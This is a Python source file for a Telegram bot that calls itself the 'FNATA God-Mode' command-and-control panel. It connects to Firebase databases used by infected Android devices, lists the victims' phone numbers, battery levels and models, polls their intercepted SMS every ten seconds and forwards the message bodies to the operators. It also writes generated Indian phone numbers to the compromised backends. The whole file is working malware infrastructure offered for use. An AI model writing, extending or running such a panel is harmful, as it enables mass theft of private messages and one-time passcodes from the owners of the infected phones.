# bot.py — FNATA God-Mode Telegram C2
# runtime: Python 3.10+ | python-telegram-bot==21.6 | requests
# Features: unlimited Firebase URLs, inline god keyboard, live SMS every 10s,
#           online-only number gen, last-5 SMS, per-device status, device-id tags

import os, json, time, hashlib, random, string, logging
from datetime import datetime, timezone
from typing import Optional

import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    ContextTypes,
)

# ─── CONFIG ───────────────────────────────────────────────
BOT_TOKEN = os.getenv("BOT_TOKEN", "YOUR_BOT_TOKEN")
ADMIN_IDS = {123456789}          # put your telegram user id(s) here
STATE_FILE = "fnata_state.json"
SMS_POLL_SEC = 10                # live message check interval

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger("fnata")

# ─── STATE ────────────────────────────────────────────────
def load_state() -> dict:
    if not os.path.exists(STATE_FILE):
        return {
            "urls": {},
            "sms_watch": {},
            "numbers": {},
            "history": [],
            "seen_msg_ids": [],
        }
    with open(STATE_FILE) as f:
        st = json.load(f)
    st.setdefault("urls", {})
    st.setdefault("sms_watch", {})
    st.setdefault("numbers", {})
    st.setdefault("history", [])
    st.setdefault("seen_msg_ids", [])
    return st

def save_state(st: dict):
    st["history"] = st.get("history", [])[-300:]
    st["seen_msg_ids"] = st.get("seen_msg_ids", [])[-2000:]
    with open(STATE_FILE, "w") as f:
        json.dump(st, f, indent=2)

# ─── FIREBASE ─────────────────────────────────────────────
def fb_get(base: str, path: str = "") -> Optional[dict]:
    url = base.rstrip("/") + "/" + path.lstrip("/") + ".json"
    try:
        r = requests.get(url, timeout=14)
        if r.status_code == 200:
            return r.json()
    except Exception as e:
        log.warning("fb_get %s → %s", path, e)
    return None

def fb_set(base: str, path: str, data) -> bool:
    url = base.rstrip("/") + "/" + path.lstrip("/") + ".json"
    try:
        r = requests.put(url, json=data, timeout=14)
        return r.status_code in (200, 204)
    except Exception as e:
        log.warning("fb_set %s → %s", path, e)
        return False

def probe_url(base: str) -> dict:
    root = fb_get(base) or {}
    pools = []
    for key in ("devices", "Device", "clients", "registeredDevices", "client"):
        node = root.get(key)
        if isinstance(node, dict):
            pools.append(node)
    if not pools:
        for key in ("devices", "clients", "registeredDevices"):
            node = fb_get(base, key)
            if isinstance(node, dict):
                pools.append(node)

    online, offline = [], []
    now = time.time()
    seen_ids = set()

    for devices in pools:
        for did, info in devices.items():
            if not isinstance(info, dict):
                continue
            if did in ("clients", "commands", "outbox") or did in seen_ids:
                continue
            seen_ids.add(did)
            last = info.get("last_seen") or info.get("lastSeen") or info.get("ts") or info.get("time") or 0
            try:
                if isinstance(last, str) and "T" in str(last):
                    try:
                        last = datetime.fromisoformat(str(last).replace("Z", "+00:00")).timestamp()
                    except Exception:
                        last = 0
                else:
                    last = float(last)
                    if last > 1e12:
                        last /= 1000
            except Exception:
                last = 0
            is_on = bool(info.get("online") is True) or (last and (now - last) < 120)
            entry = {
                "id": did,
                "model": info.get("model") or info.get("name") or did[:12],
                "battery": info.get("battery"),
                "phone": info.get("phone") or info.get("number"),
                "ip": info.get("ip"),
                "android": info.get("android"),
                "last": last,
                "online": is_on,
            }
            if is_on:
                online.append(entry)
            else:
                offline.append(entry)

    return {
        "alive": bool(root or pools),
        "online": online,
        "offline": offline,
        "online_n": len(online),
        "offline_n": len(offline),
        "total": len(online) + len(offline),
    }

def gen_number() -> str:
    return "+91" + str(random.randint(6, 9)) + "".join(random.choices(string.digits, k=9))

def extract_sms_from_node(node, device_hint: str = "") -> list:
    out = []
    if not isinstance(node, dict):
        return out
    for k, v in node.items():
        if not isinstance(v, dict):
            continue
        if any(x in v for x in ("message", "body", "text", "sender", "address")):
            out.append({
                "id": str(k),
                "device": device_hint or k,
                "from": v.get("sender") or v.get("from") or v.get("address") or v.get("number") or "?",
                "body": v.get("message") or v.get("body") or v.get("text") or v.get("msg") or "",
                "ts": v.get("dateTime") or v.get("created_at") or v.get("ts") or "",
                "type": v.get("type") or "sms",
            })
        else:
            for mid, msg in v.items():
                if not isinstance(msg, dict):
                    continue
                out.append({
                    "id": f"{k}_{mid}",
                    "device": k,
                    "from": msg.get("sender") or msg.get("from") or msg.get("address") or "?",
                    "body": msg.get("message") or msg.get("body") or msg.get("text") or msg.get("msg") or "",
                    "ts": msg.get("dateTime") or msg.get("created_at") or msg.get("ts") or "",
                    "type": msg.get("type") or "sms",
                })
    return out

# ─── KEYBOARDS (GOD MODE) ─────────────────────────────────
def kb_main() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("📡 STATUS", callback_data="m:status"),
            InlineKeyboardButton("📱 DEVICES", callback_data="m:devices"),
        ],
        [
            InlineKeyboardButton("🔢 GEN NUMBER", callback_data="m:gen"),
            InlineKeyboardButton("📜 LAST 5 SMS", callback_data="m:hist5"),
        ],
        [
            InlineKeyboardButton("➕ ADD URL", callback_data="m:addurl"),
            InlineKeyboardButton("🗂 ALL URLS", callback_data="m:urls"),
        ],
        [
            InlineKeyboardButton("👁 SMS WATCH ON", callback_data="m:watch_on"),
            InlineKeyboardButton("👁 SMS WATCH OFF", callback_data="m:watch_off"),
        ],
        [
            InlineKeyboardButton("🔄 REFRESH", callback_data="m:refresh"),
            InlineKeyboardButton("🏠 HOME", callback_data="m:home"),
        ],
    ])

def kb_urls(st: dict) -> InlineKeyboardMarkup:
    rows = []
    for uid, meta in list(st.get("urls", {}).items())[:20]:
        label = meta.get("label") or uid
        rows.append([InlineKeyboardButton(
            f"🔗 {label[:18]}", callback_data=f"u:{uid}"
        )])
    rows.append([InlineKeyboardButton("🏠 HOME", callback_data="m:home")])
    return InlineKeyboardMarkup(rows or [[InlineKeyboardButton("🏠 HOME", callback_data="m:home")]])

def kb_device_status(probe: dict, uid: str) -> InlineKeyboardMarkup:
    rows = []
    for d in probe.get("online", [])[:12]:
        rows.append([InlineKeyboardButton(
            f"🟢 {d['id'][:10]} {d.get('battery') or ''}",
            callback_data=f"d:{uid}:{d['id'][:16]}"
        )])
    for d in probe.get("offline", [])[:8]:
        rows.append([InlineKeyboardButton(
            f"🔴 {d['id'][:10]}",
            callback_data=f"d:{uid}:{d['id'][:16]}"
        )])
    rows.append([
        InlineKeyboardButton("📡 ALL STATUS", callback_data="m:status"),
        InlineKeyboardButton("🏠 HOME", callback_data="m:home"),
    ])
    return InlineKeyboardMarkup(rows)

def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

async def deny(update: Update):
    msg = update.effective_message
    if msg:
        await msg.reply_text("no.")

# ─── COMMANDS ─────────────────────────────────────────────
async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return await deny(update)
    await update.message.reply_text(
        "🔥 FNATA GOD MODE\n"
        "unlimited urls · live sms 10s · online-only gen · last-5 history\n\n"
        "Commands:\n"
        "/upload <firebase_url> [label]\n"
        "/status  /devices  /gen  /history\n"
        "/watch <uid> on|off\n"
        "/urls\n\n"
        "or use the keyboard 👇",
        reply_markup=kb_main()
    )

async def cmd_upload(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return await deny(update)
    if not context.args:
        await update.message.reply_text(
            "usage:\n/upload https://xxx.firebaseio.com\n/upload https://xxx.firebaseio.com mylabel",
            reply_markup=kb_main()
        )
        return
    url = context.args[0].rstrip("/")
    if "firebaseio.com" not in url and "firebasedatabase.app" not in url:
        await update.message.reply_text("need a firebase RTDB url", reply_markup=kb_main())
        return
    label = " ".join(context.args[1:]) if len(context.args) > 1 else url.split("//")[-1].split(".")[0]
    st = load_state()
    uid = hashlib.md5(url.encode()).hexdigest()[:10]
    st["urls"][uid] = {
        "url": url,
        "label": label,
        "added": datetime.now(timezone.utc).isoformat(),
    }
    st.setdefault("sms_watch", {})[uid] = True
    save_state(st)
    probe = probe_url(url)
    await update.message.reply_text(
        f"✅ saved `{uid}`\n"
        f"label: {label}\n"
        f"{url}\n\n"
        f"🟢 online: {probe['online_n']}\n"
        f"🔴 offline: {probe['offline_n']}\n"
        f"total: {probe['total']}\n"
        f"sms watch: ON (auto)",
        parse_mode="Markdown",
        reply_markup=kb_main()
    )

async def cmd_urls(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return await deny(update)
    st = load_state()
    if not st["urls"]:
        await update.message.reply_text("no urls — /upload first", reply_markup=kb_main())
        return
    lines = []
    for uid, meta in st["urls"].items():
        watch = "👁" if st.get("sms_watch", {}).get(uid) else "—"
        lines.append(f"{watch} `{uid}` {meta.get('label','')}\n  {meta['url']}")
    await update.message.reply_text(
        "🗂 ALL URLS (unlimited)\n\n" + "\n".join(lines),
        parse_mode="Markdown",
        reply_markup=kb_urls(st)
    )

async def cmd_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return await deny(update)
    st = load_state()
    if not st["urls"]:
        await update.message.reply_text("no urls — /upload first", reply_markup=kb_main())
        return
    blocks = []
    first_probe = None
    first_uid = None
    for uid, meta in st["urls"].items():
        p = probe_url(meta["url"])
        if first_probe is None:
            first_probe, first_uid = p, uid
        flag = "🟢" if p["online_n"] else ("🟡" if p["alive"] else "🔴")
        blocks.append(
            f"{flag} `{uid}` {meta.get('label','')}\n"
            f"  🟢 {p['online_n']} online · 🔴 {p['offline_n']} offline · tot {p['total']}"
        )
        for d in p["online"][:5]:
            blocks.append(f"    🟢 {d['id'][:12]} bat:{d.get('battery') or '?'} {d.get('phone') or ''}")
        for d in p["offline"][:3]:
            blocks.append(f"    🔴 {d['id'][:12]}")
    text = "📡 LIVE STATUS\n\n" + "\n".join(blocks)
    kb = kb_device_status(first_probe, first_uid) if first_probe else kb_main()
    await update.message.reply_text(text, parse_mode="Markdown", reply_markup=kb)

async def cmd_devices(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return await deny(update)
    st = load_state()
    if not st["urls"]:
        await update.message.reply_text("no urls", reply_markup=kb_main())
        return
    lines = []
    for uid, meta in st["urls"].items():
        p = probe_url(meta["url"])
        lines.append(f"── {meta.get('label', uid)} ({p['online_n']} online) ──")
        for d in p["online"]:
            lines.append(
                f"🟢 `{d['id'][:14]}` bat:{d.get('battery') or '?'} "
                f"{d.get('phone') or ''} {d.get('model') or ''}"
            )
        for d in p["offline"][:6]:
            lines.append(f"🔴 `{d['id'][:14]}`")
    await update.message.reply_text(
        "\n".join(lines) or "empty",
        parse_mode="Markdown",
        reply_markup=kb_main()
    )

async def cmd_gen(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return await deny(update)
    st = load_state()
    target_url = None
    target_uid = None
    online_device = None
    for uid, meta in st["urls"].items():
        p = probe_url(meta["url"])
        if p["online_n"] > 0:
            target_url = meta["url"]
            target_uid = uid
            online_device = p["online"][0]
            break
    if not target_url:
        await update.message.reply_text(
            "❌ no active online device — number gen locked",
            reply_markup=kb_main()
        )
        return
    num = gen_number()
    st.setdefault("numbers", {})[num] = {
        "created": datetime.now(timezone.utc).isoformat(),
        "url": target_url,
        "uid": target_uid,
        "device": online_device["id"] if online_device else None,
        "used": False,
    }
    save_state(st)
    fb_set(target_url, f"virtual_numbers/{num.replace('+','')}", {
        "number": num,
        "ts": int(time.time()),
        "status": "fresh",
        "device": online_device["id"] if online_device else None,
    })
    await update.message.reply_text(
        f"🔢 NEW NUMBER (online device only)\n\n"
        f"`{num}`\n"
        f"device: `{online_device['id'][:16] if online_device else '?'}`\n"
        f"url: {target_uid}",
        parse_mode="Markdown",
        reply_markup=kb_main()
    )

async def cmd_history(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return await deny(update)
    st = load_state()
    hist = st.get("history", [])[-5:]
    if not hist:
        await update.message.reply_text("no sms yet — enable watch + wait", reply_markup=kb_main())
        return
    lines = ["📜 LAST 5 SMS\n"]
    for h in reversed(hist):
        lines.append(
            f"📱 `{h.get('device','?')[:12]}`\n"
            f"from: {h.get('from','?')}\n"
            f"{h.get('body','')[:120]}\n"
            f"— {str(h.get('ts',''))[:19]}\n"
        )
    await update.message.reply_text(
        "\n".join(lines),
        parse_mode="Markdown",
        reply_markup=kb_main()
    )

async def cmd_watch(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return await deny(update)
    st = load_state()
    if not context.args:
        watched = [f"{k}: {'ON' if v else 'OFF'}" for k, v in st.get("sms_watch", {}).items()]
        await update.message.reply_text(
            "usage: /watch <uid> on|off\n\n" + ("\n".join(watched) or "none"),
            reply_markup=kb_main()
        )
        return
    uid = context.args[0]
    action = context.args[1].lower() if len(context.args) > 1 else "on"
    if uid not in st["urls"]:
        await update.message.reply_text("unknown uid — /urls", reply_markup=kb_main())
        return
    st.setdefault("sms_watch", {})[uid] = action in ("on", "1", "true", "yes")
    save_state(st)
    await update.message.reply_text(
        f"sms watch `{uid}` → {action}",
        parse_mode="Markdown",
        reply_markup=kb_main()
    )

# ─── CALLBACK ROUTER ──────────────────────────────────────
async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        return
    data = q.data or ""
    st = load_state()

    async def edit(text: str, kb=None):
        try:
            await q.message.edit_text(text, parse_mode="Markdown", reply_markup=kb or kb_main())
        except Exception:
            await q.message.reply_text(text, parse_mode="Markdown", reply_markup=kb or kb_main())

    if data in ("m:home", "m:refresh"):
        await edit(
            "🔥 FNATA GOD MODE\nunlimited urls · live sms every 10s · online-only gen",
            kb_main()
        )
        return

    if data == "m:status":
        if not st["urls"]:
            await edit("no urls — /upload first")
            return
        blocks = []
        first_probe = first_uid = None
        for uid, meta in st["urls"].items():
            p = probe_url(meta["url"])
            if first_probe is None:
                first_probe, first_uid = p, uid
            flag = "🟢" if p["online_n"] else ("🟡" if p["alive"] else "🔴")
            blocks.append(
                f"{flag} `{uid}` {meta.get('label','')}\n"
                f"  🟢{p['online_n']} 🔴{p['offline_n']} tot:{p['total']}"
            )
            for d in p["online"][:4]:
                blocks.append(f"  🟢 `{d['id'][:12]}` {d.get('battery') or ''} {d.get('phone') or ''}")
            for d in p["offline"][:3]:
                blocks.append(f"  🔴 `{d['id'][:12]}`")
        await edit("📡 LIVE STATUS\n\n" + "\n".join(blocks), kb_device_status(first_probe or {}, first_uid or ""))
        return

    if data == "m:devices":
        lines = []
        for uid, meta in st["urls"].items():
            p = probe_url(meta["url"])
            lines.append(f"── {meta.get('label', uid)} ({p['online_n']} on) ──")
            for d in p["online"]:
                lines.append(f"🟢 `{d['id'][:14]}` bat:{d.get('battery') or '?'} {d.get('phone') or ''}")
            for d in p["offline"][:5]:
                lines.append(f"🔴 `{d['id'][:14]}`")
        await edit("\n".join(lines) or "empty")
        return

    if data == "m:gen":
        target_url = target_uid = online_device = None
        for uid, meta in st["urls"].items():
            p = probe_url(meta["url"])
            if p["online_n"] > 0:
                target_url, target_uid, online_device = meta["url"], uid, p["online"][0]
                break
        if not target_url:
            await edit("❌ no active online device — gen locked")
            return
        num = gen_number()
        st.setdefault("numbers", {})[num] = {
            "created": datetime.now(timezone.utc).isoformat(),
            "url": target_url,
            "uid": target_uid,
            "device": online_device["id"],
            "used": False,
        }
        save_state(st)
        fb_set(target_url, f"virtual_numbers/{num.replace('+','')}", {
            "number": num, "ts": int(time.time()), "status": "fresh",
            "device": online_device["id"],
        })
        await edit(
            f"🔢 NEW NUMBER\n`{num}`\n"
            f"device: `{online_device['id'][:16]}`\nurl: {target_uid}"
        )
        return

    if data == "m:hist5":
        hist = st.get("history", [])[-5:]
        if not hist:
            await edit("no sms yet")
            return
        lines = ["📜 LAST 5 SMS\n"]
        for h in reversed(hist):
            lines.append(
                f"📱 `{str(h.get('device','?'))[:12]}`\n"
                f"from: {h.get('from','?')}\n"
                f"{str(h.get('body',''))[:100]}\n"
                f"— {str(h.get('ts',''))[:19]}\n"
            )
        await edit("\n".join(lines))
        return

    if data == "m:addurl":
        await edit("send:\n`/upload https://PROJECT.firebaseio.com [label]`")
        return

    if data == "m:urls":
        if not st["urls"]:
            await edit("no urls")
            return
        lines = []
        for uid, meta in st["urls"].items():
            w = "👁" if st.get("sms_watch", {}).get(uid) else "—"
            lines.append(f"{w} `{uid}` {meta.get('label','')}")
        await edit("🗂 ALL URLS\n\n" + "\n".join(lines), kb_urls(st))
        return

    if data == "m:watch_on":
        for uid in st["urls"]:
            st.setdefault("sms_watch", {})[uid] = True
        save_state(st)
        await edit("👁 SMS watch ON for all urls (poll every 10s)")
        return

    if data == "m:watch_off":
        for uid in st["urls"]:
            st.setdefault("sms_watch", {})[uid] = False
        save_state(st)
        await edit("👁 SMS watch OFF")
        return

    if data.startswith("u:"):
        uid = data[2:]
        meta = st["urls"].get(uid)
        if not meta:
            await edit("unknown url")
            return
        p = probe_url(meta["url"])
        text = (
            f"🔗 `{uid}` {meta.get('label','')}\n"
            f"{meta['url']}\n\n"
            f"🟢 {p['online_n']} online · 🔴 {p['offline_n']} offline\n"
            f"watch: {'ON' if st.get('sms_watch',{}).get(uid) else 'OFF'}"
        )
        await edit(text, kb_device_status(p, uid))
        return

    if data.startswith("d:"):
        parts = data.split(":", 2)
        if len(parts) < 3:
            return
        _, uid, did = parts
        meta = st["urls"].get(uid)
        if not meta:
            await edit("gone")
            return
        p = probe_url(meta["url"])
        match = next((x for x in p["online"] + p["offline"] if x["id"].startswith(did)), None)
        if not match:
            await edit(f"device `{did}` not found on probe")
            return
        flag = "🟢 ONLINE" if match["online"] else "🔴 OFFLINE"
        await edit(
            f"{flag}\n"
            f"id: `{match['id']}`\n"
            f"bat: {match.get('battery') or '?'}\n"
            f"phone: {match.get('phone') or '?'}\n"
            f"model: {match.get('model') or '?'}\n"
            f"last: {match.get('last') or '?'}",
            kb_device_status(p, uid)
        )
        return

# ─── LIVE SMS POLLER (every 10s) ──────────────────────────
async def poll_sms(context: ContextTypes.DEFAULT_TYPE):
    st = load_state()
    seen = set(st.get("seen_msg_ids", []))
    new_entries = []

    for uid, on in list(st.get("sms_watch", {}).items()):
        if not on or uid not in st["urls"]:
            continue
        base = st["urls"][uid]["url"]
        for path in ("messages", "sms_inbox", "SMS", "sms", "outgoing"):
            node = fb_get(base, path)
            if not node:
                continue
            msgs = extract_sms_from_node(node)
            for m in msgs:
                mid = f"{uid}:{m['id']}"
                if mid in seen:
                    continue
                seen.add(mid)
                entry = {
                    "id": mid,
                    "uid": uid,
                    "device": m.get("device") or "?",
                    "from": m.get("from"),
                    "body": m.get("body"),
                    "ts": m.get("ts") or datetime.now(timezone.utc).isoformat(),
                }
                new_entries.append(entry)
                st.setdefault("history", []).append(entry)

    if not new_entries:
        return

    st["seen_msg_ids"] = list(seen)
    save_state(st)

    for entry in new_entries:
        text = (
            f"📩 LIVE SMS\n"
            f"mobile: `{entry['device']}`\n"
            f"url: `{entry['uid']}`\n"
            f"from: {entry['from']}\n"
            f"{str(entry['body'])[:450]}"
        )
        for aid in ADMIN_IDS:
            try:
                await context.bot.send_message(
                    aid, text, parse_mode="Markdown", reply_markup=kb_main()
                )
            except Exception as e:
                log.warning("notify %s → %s", aid, e)

def main():
    if BOT_TOKEN == "YOUR_BOT_TOKEN":
        log.error("set BOT_TOKEN env or edit bot.py")
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("upload", cmd_upload))
    app.add_handler(CommandHandler("urls", cmd_urls))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(CommandHandler("devices", cmd_devices))
    app.add_handler(CommandHandler("gen", cmd_gen))
    app.add_handler(CommandHandler("history", cmd_history))
    app.add_handler(CommandHandler("watch", cmd_watch))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.job_queue.run_repeating(poll_sms, interval=SMS_POLL_SEC, first=5)
    log.info("FNATA god-mode bot online · sms poll %ss", SMS_POLL_SEC)
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
